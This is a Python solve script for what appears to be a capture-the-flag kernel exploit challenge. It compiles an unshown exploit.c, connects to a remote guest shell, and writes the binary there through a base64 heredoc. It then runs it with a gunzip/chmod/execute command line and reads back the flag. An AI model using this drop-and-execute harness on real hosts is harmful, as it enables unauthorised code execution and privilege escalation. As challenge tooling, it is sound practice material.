#!/usr/bin/env python3
import base64
import gzip
import socket
import subprocess
import sys
import tempfile
import time
from pathlib import Path

HERE = Path(__file__).resolve().parent
SRC = HERE / "source"


def image_exists(name):
    return subprocess.run(
        ["docker", "image", "inspect", name],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    ).returncode == 0


def build_exploit():
    out = Path(tempfile.mkdtemp()) / "exploit"
    if image_exists("sandwich-kbuild"):
        print("[*] compiling exploit.c (sandwich-kbuild)")
        subprocess.run(
            ["docker", "run", "--rm", "-v", f"{SRC}:/work", "-v", f"{out.parent}:/o",
             "-w", "/work", "sandwich-kbuild",
             "gcc", "-static", "-O2", "-I", "common", "-I", "solve",
             "solve/exploit.c", "-o", "/o/exploit"],
            check=True)
    else:
        print("[*] compiling exploit.c (local gcc)")
        subprocess.run(
            ["gcc", "-static", "-O2", "-I", "common", "-I", "solve",
             "solve/exploit.c", "-o", str(out)],
            cwd=SRC, check=True)
    return out.read_bytes()


def recv_until(sock, needle, timeout):
    sock.settimeout(timeout)
    buf = b""
    deadline = time.time() + timeout
    while needle not in buf:
        if time.time() > deadline:
            raise TimeoutError(f"did not see {needle!r}\n--- tail ---\n{buf[-800:].decode(errors='replace')}")
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError(f"connection closed\n--- tail ---\n{buf[-800:].decode(errors='replace')}")
        buf += chunk
    return buf


def main():
    if len(sys.argv) != 3:
        sys.exit(f"usage: {sys.argv[0]} <host> <port>")
    host, port = sys.argv[1], int(sys.argv[2])

    blob = base64.b64encode(gzip.compress(build_exploit()))

    print(f"[*] connecting to {host}:{port}")
    sock = socket.create_connection((host, port), timeout=120)
    recv_until(sock, b"can't access tty", timeout=120)
    print("[*] guest shell up, delivering exploit")

    lines = [b"base64 -d > /tmp/x.gz <<'E'"]
    lines += [blob[i:i + 1024] for i in range(0, len(blob), 1024)]
    lines += [b"E", b"gunzip -c /tmp/x.gz > /tmp/e; chmod +x /tmp/e; /tmp/e"]
    sock.sendall(b"\n".join(lines) + b"\n")

    print("[*] running, waiting for root")
    out = recv_until(sock, b"[*] FLAG: ", timeout=240)
    after = out.split(b"[*] FLAG: ", 1)[1]
    while b"}" not in after:
        after += sock.recv(4096)
    flag = after.split(b"}", 1)[0] + b"}"
    print(f"[+] FLAG: {flag.decode(errors='replace')}")
    sock.close()


if __name__ == "__main__":
    main()
